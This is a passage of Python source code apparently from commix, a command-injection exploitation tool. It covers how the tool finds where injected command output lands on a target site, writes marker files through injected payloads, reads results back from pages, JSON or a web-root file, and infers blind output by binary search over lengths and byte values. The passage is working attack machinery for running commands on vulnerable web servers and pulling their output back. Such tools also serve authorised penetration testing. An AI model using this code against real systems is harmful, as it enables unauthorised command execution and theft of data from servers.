      output = scheme + "://" + netloc + "/" + OUTPUT_TEXTFILE
      if not settings.DEFINED_WEBROOT or (settings.MULTI_TARGETS and not settings.RECHECK_FILE_FOR_EXTRACTION):
        if settings.MULTI_TARGETS:
          settings.RECHECK_FILE_FOR_EXTRACTION = True
        refusals = 0
        while True:
          message =  "Do you want to use the URL '" + output
          message += "' to receive the execution output? [Y/n] "
          procced_option = common.read_input(message, default="Y", check_batch=True)
          if procced_option in settings.CHOICE_YES:
            settings.DEFINED_WEBROOT = output
            break
          elif procced_option in settings.CHOICE_NO:
            message =  "Enter URL to receive "
            message += "the execution output "
            message = common.read_input(message, default=output, check_batch=True)
            # A path on the target answers the question as well as the whole URL does, and is what
            # a sink serving the file through a script is most naturally named by.
            if message.startswith("/"):
              target = _urllib.parse.urlparse(url)
              message = target.scheme + "://" + target.netloc + message
            if not re.search(r'^(?:http)s?://', message, re.I):
              common.invalid_option(message)
              # An answer that cannot change is an answer that cannot be asked for again: a run
              # that is not being watched, or one answering from '--answers', would otherwise be
              # put the same question for as long as it is left alone.
              refusals += 1
              if refusals >= settings.MAX_INVALID_URL_ANSWERS:
                err_msg = "The URL to receive the execution output must start with 'http://' or "
                err_msg += "'https://', and '" + str(message) + "' does not."
                settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
                raise SystemExit(settings.EXIT_FAILURE)
            else:
              output = settings.DEFINED_WEBROOT = message
              info_msg = "Using '" + output
              info_msg += "' for execution output."
              settings.print_data_to_stdout(settings.print_info_msg(info_msg))
              settings.RECHECK_FILE_FOR_EXTRACTION = True
              break
          elif procced_option in settings.CHOICE_QUIT:
            raise SystemExit()
          else:
            common.invalid_option(procced_option)
            pass
    else:
        output = custom_web_root(url, OUTPUT_TEXTFILE)
  else:
    output = settings.DEFINED_WEBROOT

  # Announced once: the same URL is requested again for every separator tried.
  if settings.VERBOSITY_LEVEL != 0 and output != settings.LAST_ANNOUNCED_OUTPUT_FILE:
    settings.LAST_ANNOUNCED_OUTPUT_FILE = output
    debug_msg = "Expecting the command execution output at '" + output + "'."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

  return output

"""
Every URL the written file could be reachable at, the one already settled on first.

A web root says where the file lands on disk, not where that is on the site - the directories
between the document root and it are not in it to be read. Rather than guess which of them the
document root ends at, each is tried in turn, starting with the shallowest.
"""
def output_file_candidates(output, url, OUTPUT_TEXTFILE):
  candidates = [output]
  if menu.options.web_root:
    parsed = _urllib.parse.urlparse(url)
    parts = [part for part in menu.options.web_root.replace("\\", "/").split("/") if part]
    for depth in range(1, len(parts) + 1):
      candidate = parsed.scheme + "://" + parsed.netloc + "/" + "/".join(parts[-depth:]) + "/" + OUTPUT_TEXTFILE
      if candidate not in candidates:
        candidates.append(candidate)
  return candidates

"""
The response holding the written file, from whichever URL it turns out to be reachable at.
"""
def fetch_output_response(url, OUTPUT_TEXTFILE, timesec, technique):
  output = injection_output(url, OUTPUT_TEXTFILE, timesec, technique)
  for candidate in output_file_candidates(output, url, OUTPUT_TEXTFILE):
    try:
      response = checks.get_response(candidate)
    except (_urllib.error.HTTPError, _urllib.error.URLError):
      continue
    if type(response) is bool or response is None:
      continue
    if candidate != output:
      # Settled here, so the rest of the run asks for the one that answered rather than trying again.
      settings.DEFINED_WEBROOT = candidate
      info_msg = "Reading the execution output from '" + candidate + "'."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    return response
  # The command may well have run and written its output - what could not be done is read it back,
  # which is a different thing to say than that nothing came of the command.
  warn_msg = "The execution output could not be read at '" + output + "'. "
  warn_msg += "The file is written where '--web-root' says, so what is needed is the URL that serves it."
  settings.print_once(warn_msg)
  return None

"""
The output file's contents, read the way the command's own output is read - so that what the file
held before a command can be told from what it holds after one.

Only the newlines it ends with come off. A substitution drops those and stops at the first byte
that is not one, which is what the techniques reading their answer off the page hand back, so this
hands back the same. Stripped at both ends instead, a command whose output was indented, or padded,
or was whitespace altogether came back without the part of it that said so: an output of a tab,
three spaces, 'X' and seven more tabs arrived as 'X'. A carriage return taken off with them is the
same mistake one byte smaller - an output ending 'a\r\nb\r\n' came back as 'a\r\nb', where a
substitution hands back the carriage return that break left behind. A Windows target's own are
dropped below, where they are the target's and not the command's.
"""
def output_file_content(response):
  content = checks.process_page_content(response, action="encode")
  content = content.rstrip(settings.END_LINE.LF)
  # The bytes the file's own encoding could not read, back as the bytes the target wrote.
  content = checks.output_as_printed(content)
  if settings.TARGET_OS == settings.OS.WINDOWS:
    content = content.replace(settings.END_LINE.CR, "")
  return content

"""
What the target says about the output file itself, which is how a read can tell that the write
landed.

An entity tag changes whenever the file does - its size and the moment it was last written are what
it is made of - and a last-modified date says the same thing a second at a time. Both are the
target's own account of the file, so neither depends on this machine's clock agreeing with the
target's.
"""
def output_file_validator(response):
  try:
    served = response.info()
  except Exception:
    return None
  validator = served.get("ETag") or served.get("Last-Modified")
  if not validator:
    return None
  validator = validator.strip()
  # A weak tag is the same tag, marked as one the target will not compare byte for byte itself.
  return validator[2:] if validator.startswith("W/") else validator

"""
Whether what came back is this command's output rather than what the file held before it.

A command the target never ran - a request it refused, a payload its shell would not parse - leaves
the file exactly as it was, and reading it then answers with whatever wrote it last: the marker the
detection phase put there, or the output of the command before this one. Handed back as this
command's own, that is a wrong answer rather than a missing one, which is the worse of the two.

Both the contents and the file's own validator have to be what they were for the write to be called
missing. A command run twice writes the file again, so the validator moves even where the output it
wrote is identical - except where the validator's own resolution (a 'Last-Modified' in whole
seconds, an 'ETag' built from it) cannot tell two writes a moment apart from one write that never
happened - and where the target serves no validator at all, nothing is withheld.

The same command asked for a second time is exactly that case: its output is identical because it is
the same command, not because nothing ran. Told apart from a write that never landed by the command
each answer belongs to - carried in rather than read off the content again, since the content is
what is in question. A content/validator match against the baseline no command has written yet
(`previous_cmd` is 'None') is still read the strict way: nothing but a command has ever been asked to
change that file, so a match against it is the file exactly as detection left it.
"""
def output_file_is_stale(content, validator, previous_content, previous_validator, cmd=None, previous_cmd=None):
  if not (validator is not None and previous_validator is not None and
          validator == previous_validator and content == previous_content):
    return False
  return previous_cmd is None or cmd != previous_cmd

"""
What the output file holds before any command has been run through it, remembered so that a command
the target never runs cannot have it answered back as its own output.
"""
def remember_output_file(response):
  if response is None or type(response) is bool:
    return
  settings.LAST_OUTPUT_FILE_CONTENT = output_file_content(response)
  settings.LAST_OUTPUT_FILE_VALIDATOR = output_file_validator(response)
  # No command wrote this - it is whatever detection left the file holding.
  settings.LAST_OUTPUT_FILE_CMD = None
  settings.FILE_BASED_GROUPING = True
  settings.OUTPUT_FILE_MARKER = settings.LAST_OUTPUT_FILE_CONTENT if settings.LAST_OUTPUT_FILE_VALIDATOR is None else None

"""
Leave a marker in the output file ahead of a command, where the target says nothing about the file
that would tell its new contents from its old ones. Written with the payload detection was
confirmed with, and not again while the last one is still there.
"""
def mark_output_file(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter):
  if settings.LAST_OUTPUT_FILE_CONTENT is None or settings.LAST_OUTPUT_FILE_VALIDATOR is not None or settings.OUTPUT_FILE_MARKER:
    return
  payloads = checks.file_based_payloads()
  marker = "".join(random.choice(string.ascii_uppercase) for _ in range(6))
  decision = payloads.decision_alter_interpreter if interpreter else payloads.decision
  requests.perform_injection(prefix, suffix, whitespace, decision(separator, marker, OUTPUT_TEXTFILE), vuln_parameter, http_request_method, url)
  settings.OUTPUT_FILE_MARKER = marker

"""
Evaluate test results.
"""
def injection_test_results(response, TAG, randvcalc, technique, payload=None):
  # A bool is what a request that was not answered comes back as - a 404 included, which is not a page either.
  if isinstance(response, bool) or response is None:
    return False

  if technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED:
    try:
      import html
      unescape = html.unescape
    except ImportError:  # Python 2
      unescape = _html_parser.HTMLParser().unescape
    # Check the execution results
    html_data = checks.process_page_content(response, action="decode", guard=TAG)
    html_data = html_data.replace(settings.END_LINE.LF,settings.SINGLE_WHITESPACE)
    # cleanup string / unescape html to string
    html_data = checks.percent_decoded_once(html_data, response, TAG)
    html_data = unescape(html_data)
    html_data = checks.remove_reflected_values(html_data, payload)
    if settings.SKIP_CALC:
      shell = re.findall(r"" + TAG + TAG + TAG, html_data)
    else:
      shell = re.findall(r"" + TAG + str(randvcalc) + TAG  + TAG, html_data)
    settings.PRINTED_ESCAPE_LEFT = bool(shell) and checks.printed_escape_left(html_data, shell[0])
    if len(shell) > 1:
      shell = shell[0]
  else:
    html_data = checks.process_page_content(response, action="decode", guard=TAG)
    # A Windows target ends its lines with CRLF, so every line break counts as the one whitespace
    # the markers are looked up with.
    html_data = re.sub(r"[" + settings.END_LINE.CR + settings.END_LINE.LF + r"]+", settings.SINGLE_WHITESPACE, html_data)
    html_data = checks.remove_reflected_values(html_data, payload)
    if settings.SKIP_CALC:
      shell = re.findall(r"" + TAG + settings.SINGLE_WHITESPACE + TAG + settings.SINGLE_WHITESPACE + TAG + settings.SINGLE_WHITESPACE , html_data)
    else:
      shell = re.findall(r"" + TAG + settings.SINGLE_WHITESPACE + str(randvcalc) + settings.SINGLE_WHITESPACE + TAG + settings.SINGLE_WHITESPACE + TAG + settings.SINGLE_WHITESPACE , html_data)

  return shell

"""
Command execution results.
"""
def resolved_length(asks, minlen, confirmed=None, sanity=None):
  """
  How long the output is, found by growing a bracket until a length the output does not reach and
  then halving it back - with 'asks' answering whether the output is at least the length it is given.

  Nothing caps the growing but implausibility. Capped at what the run was willing to read instead,
  the search had an upper bound nothing had answered for: an output exactly that long settled one
  character short of itself, and one longer settled there too rather than being known to be longer.
  What a run is willing to read is a limit on the reading, and is applied to that.

  >>> [resolved_length(lambda _, n=n: _ <= n, 1) for n in (1, 3, 8, 100, 10000)]
  [1, 3, 8, 100, 10000]
  >>> resolved_length(lambda _: False, 1) is None
  True
  >>> resolved_length(lambda _: True, 1, sanity=64) is None
  True
  """
  confirmed = confirmed or asks
  sanity = int(sanity or settings.MAX_INFERRED_LENGTH)
  lo, hi = int(minlen) - 1, None
  candidate = max(1, int(minlen))
  while candidate <= sanity:
    if not confirmed(candidate):
      hi = candidate
      break
    lo = candidate
    candidate = candidate * settings.LENGTH_SEARCH_BASE
  """
  An answer of yes all the way up is not a very long output, it is an oracle agreeing with whatever
  it is asked - so it is disbelieved rather than reported, the way a length past what could be read
  is handed back as nothing at all instead of as the bound it ran into.
  """
  if hi is None:
    return None
  while hi - lo > 1:
    mid = (lo + hi) // 2
    if confirmed(mid):
      lo = mid
    else:
      hi = mid
  return lo if lo >= int(minlen) else None

def resolved_ordinal(asks, char_pool, expands=True):
  """
  The ordinal of one byte, found by halving the range it can be in - with 'asks' answering whether
  the byte is at least the ordinal it is given.

  The halving is never asked about its own upper bound, so a byte that reaches the pool's last
  character settles one below it, and so does a byte that carries on past the pool. That character
  is asked about on its own, and where it holds and the pool is commix's own, the rest of the range
  a byte can be is halved as well.

  >>> pool = [9, 10] + list(range(32, 127))
  >>> [resolved_ordinal(lambda _, b=b: _ <= b, pool) for b in (120, 125, 126, 127, 169, 195, 255)]
  [120, 125, 126, 127, 169, 195, 255]
  >>> resolved_ordinal(lambda _: _ <= 195, pool, expands=False)
  126
  >>> resolved_ordinal(lambda _: False, pool) is None
  True
  >>> resolved_ordinal(lambda _: _ <= 7, pool), resolved_ordinal(lambda _: _ <= 7, pool, expands=False) is None
  (7, True)
  """
  def _halve(lo, hi):
    while hi - lo > 1:
      mid = (lo + hi) // 2
      if asks(mid):
        lo = mid
      else:
        hi = mid
    return lo

  top = max(char_pool)
  floor = settings.LOWEST_BYTE if expands else min(char_pool) - 1
  lo = _halve(floor, top)
  if lo == top - 1 and asks(top):
    lo = top
    if expands and asks(top + 1) and not asks(settings.HIGHEST_BYTE + 1):
      lo = _halve(top, settings.HIGHEST_BYTE + 1)
  return lo if lo > floor else None

def injection_results(response, TAG, cmd, technique, url, OUTPUT_TEXTFILE, timesec):

  if technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED or technique == settings.INJECTION_TECHNIQUE.TIME_BASED or technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
    try:
      import html
      unescape = html.unescape
    except ImportError:  # Python 2
      unescape = _html_parser.HTMLParser().unescape
    false_result = False
    try:
      # Grab execution results
      html_data = checks.process_page_content(response, action="decode", guard=TAG)
      """
      The output as the page carried it, where its markers are found in the page as it arrived.

      Read after every per-cent escape and entity was resolved, the target's own '%25' came back as
      '%' and '&amp;amp;' as '&' - decoded twice. Taken from the page as it arrived instead, its
      entities are read once, as a browser would show them, and nothing else is changed; a page
      whose markers only show once it is decoded is read the way it always was.
      """
      try:
        as_received = checks.decode_page_body(response.read(), response, percent_decode=False, entity_decode=False)
      except Exception:
        as_received = ""
      read_as_received = isinstance(as_received, str) and (TAG + TAG) in as_received
      from_json = None
      if read_as_received:
        from_json = checks.json_strings_holding(as_received, TAG + TAG)
        html_data = as_received if from_json is None else from_json
      """
      Every line break stood in for, rather than thrown away.

      The markers are looked for on a single line, so the breaks have to come out of the way first -
      but a command's output is its own lines as much as its own characters, and replacing them with
      spaces hands back a paragraph where the target answered a list. Marked here and put back once
      what is between the markers has been taken, the way the evaluation sink below already does it.
      """
      new_line = ''.join(random.choice(string.ascii_uppercase) for i in range(6))
      """
      Each kind of break by a mark of its own, the pair taken first.

      Marked as one thing and put back as a newline, a carriage return the command printed came
      back as one: an output of 'a\rb' was answered with 'a\nb'. The three marks share a prefix,
      so one of them is still as easy to find as the single mark was, and a Windows line break is
      one mark rather than two - which is what keeps it a pair when it is put back.
      """
      page_marks = ((settings.END_LINE.CRLF, new_line + "B"), (settings.END_LINE.CR, new_line + "R"),
                    (settings.END_LINE.LF, new_line + "N"))
      for sequence, mark in page_marks:
        html_data = html_data.replace(sequence, mark)
      # cleanup string / unescape html to string
      if not read_as_received:
        html_data = checks.percent_decoded_once(html_data, response, TAG)
      html_data = unescape(html_data)
      # Lazily, so that output shown twice on a page is read as the output, not as everything between its two appearances.
      if settings.TARGET_OS == settings.OS.WINDOWS:
        shell = re.findall(r"" + TAG + TAG + "(.*?)" + TAG + TAG + settings.SINGLE_WHITESPACE, html_data)
      else:
        # From the opening marker nearest to the closing one: what a copy cut short left open is not read into the next.
        shell = re.findall(TAG + TAG + "((?:(?!" + TAG + TAG + ").)*)" + TAG + TAG + TAG, html_data)
      if not shell:
        shell = re.findall(r"" + TAG + TAG + "(.*?)" + TAG + TAG + "", html_data)
      if not shell:
        return shell
      try:
        # Clear junks
        shell = [tags.replace(TAG + TAG , settings.SINGLE_WHITESPACE) for tags in shell]
        # A JSON string writes a slash as '\/'; anywhere else that is what the output itself said.
        if not read_as_received or from_json is None and "json" in str(response.info().get(settings.CONTENT_TYPE) or "").lower():
          shell = [backslash.replace(r"\/","/") for backslash in shell]
        # The output's own line breaks, back where they were and as what they were.
        for sequence, mark in page_marks:
          shell = [marked.replace(mark, sequence) for marked in shell]
        # And the ones the target was asked to mark before it answered, which is how a break
        # survives a sink that hands back a single line of what it ran.
        shell = [marked.replace(settings.RESULTS_BASED_LF_MARKER, settings.END_LINE.LF)
                 for marked in shell]
        shell = [marked.replace(settings.RESULTS_BASED_CR_MARKER, settings.END_LINE.CR)
                 for marked in shell]
        # And the bytes the page's own encoding could not read, back as the bytes the target sent -
        # written out at the point the page was read rather than thrown away, so they are still here.
        shell = [checks.output_as_printed(kept) for kept in shell]
      except UnicodeDecodeError:
        pass
      if settings.TARGET_OS == settings.OS.WINDOWS:
        if menu.options.interpreter:
          """
          The one space this payload's own 'write-host' puts either side of the output, and only
          that - it is handed the markers and the command as separate arguments, and joins them
          with a single space each.

          Stripped of whitespace instead, a command whose output was indented, or padded, or was
          whitespace altogether came back without the part of it that said so: an output of a tab,
          three spaces, 'X' and seven more tabs arrived as 'X', the same way the file-based
          technique's own reading used to lose it.
          """
          padding = settings.SINGLE_WHITESPACE
          shell = [padded[1:-1] if padded[:1] == padding and padded[-1:] == padding else padded
                   for padded in shell]
          if "<<<<" in shell[0]:
            false_result = True
        else:
          if shell[0] == "%i" :
            false_result = True
          # The line break the command ends its last line with, which the answer keeps and the output does not.
          shell = [marked[:-len(settings.END_LINE.LF)] if marked.endswith(settings.END_LINE.LF) else marked
                   for marked in shell]
    except (AttributeError, TypeError):
      false_result = True
    if false_result:
      shell = ""

  elif technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
    new_line = ''.join(random.choice(string.ascii_uppercase) for i in range(6))
    """
    Every kind of line break stood in for, and each of them by a mark of its own.

    A carriage return the command printed is a byte of its output like any other, and marked as the
    same thing a newline is marked as, it came back as a newline: an output of 'a\rb' was answered
    with 'a\nb'. The three marks share a prefix, so one pattern still matches whichever of them the
    break a marker brought with it turned into - and the pair is taken first, so a Windows line
    break is one mark rather than two.
    """
    marks = ((settings.END_LINE.CRLF, new_line + "B"), (settings.END_LINE.CR, new_line + "R"),
             (settings.END_LINE.LF, new_line + "N"))
    any_mark = new_line + "[BRN]"
    # A break that ends a line, which is what the markers bring with them and what the output has
    # dropped from its end everywhere else in this tool. A carriage return on its own ends nothing,
    # so it stays: 'ab\r' is 'ab\r', the same way the techniques reading their answer off a
    # substitution hand it back.
    line_mark = new_line + "[BN]"
    # Grab execution results
    html_data = checks.process_page_content(response, action="decode", guard=TAG)
    for sequence, mark in marks:
      html_data = html_data.replace(sequence, mark)
    """
    What the two pairs of markers enclose, and only that.

    The payload prints its markers with 'echo', which ends each of them with a line break, so what
    sits between the pairs is one of those breaks followed by the command's own output. Read
    instead as the text between two breaks, the output had to end with a break of its own for there
    to be a second one to match: a command printing anything else - 'printf', 'echo -n', a program
    that simply does not end on one - was answered with nothing at all, and reported as a command
    that returned no output rather than as one whose output went unread. An output of several lines
    that ended without a break lost its last line the same way.

    So the break the marker brought is taken off by itself, the ones the output ends with go the
    way a substitution drops them, and every other one stays where the command put it. Nothing is
    taken off the ends beyond that: trimmed there as well, a command whose output was indented, or
    padded, or was whitespace altogether came back without the part of it that said so.
    """
    shell = re.findall(r"" + TAG + any_mark + TAG + "(.*?)" + TAG + any_mark + TAG + "", html_data)
    if not shell:
      shell = ""
    else:
      found = re.sub("^(?:" + line_mark + ")", "", shell[0], count=1)
      """
      The newlines an output ends with dropped, and only those.

      A Windows line break is marked as one mark rather than two, so a trailing one taken off whole
      took its carriage return with it: an output of 'a\r\nb\r\n' came back as 'a\r\nb', where a
      substitution would have dropped the newline alone and handed back 'a\r\nb\r'. Dropping stops
      at the first byte that is not a newline, which is what the carriage return left behind is -
      so the pair's own mark is rewritten as the one standing for that byte, and nothing after it
      is taken off.
      """
      found = re.sub("(?:" + new_line + "N)+$", "", found)
      found = re.sub("(?:" + new_line + "B)$", new_line + "R", found)
      for sequence, mark in marks:
        found = found.replace(mark, sequence)
      shell = found

  else:
    #Find the directory.
    shell = ""
    validator = None
    previous_content = settings.LAST_OUTPUT_FILE_CONTENT
    previous_validator = settings.LAST_OUTPUT_FILE_VALIDATOR
    previous_cmd = settings.LAST_OUTPUT_FILE_CMD
    marker = settings.OUTPUT_FILE_MARKER
    for attempt in range(settings.MAX_OUTPUT_FILE_READS):
      response = fetch_output_response(url, OUTPUT_TEXTFILE, timesec, technique)
      if response is not None:
        shell = output_file_content(response)
        validator = output_file_validator(response)
      # What the file held before this command is what it still holds if the write has not landed.
      if shell and shell != marker and not output_file_is_stale(shell, validator, previous_content, previous_validator, cmd, previous_cmd):
        break
      if attempt + 1 < settings.MAX_OUTPUT_FILE_READS:
        time.sleep(settings.OUTPUT_FILE_READ_DELAY)
    settings.OUTPUT_FILE_UNTOUCHED = bool(shell) and (shell == marker or output_file_is_stale(shell, validator, previous_content, previous_validator, cmd, previous_cmd))
    if settings.OUTPUT_FILE_UNTOUCHED:
      shell = ""
    else:
      settings.OUTPUT_FILE_MARKER = None
      settings.LAST_OUTPUT_FILE_CONTENT = shell
      settings.LAST_OUTPUT_FILE_VALIDATOR = validator
      settings.LAST_OUTPUT_FILE_CMD = cmd

  return shell
# eof
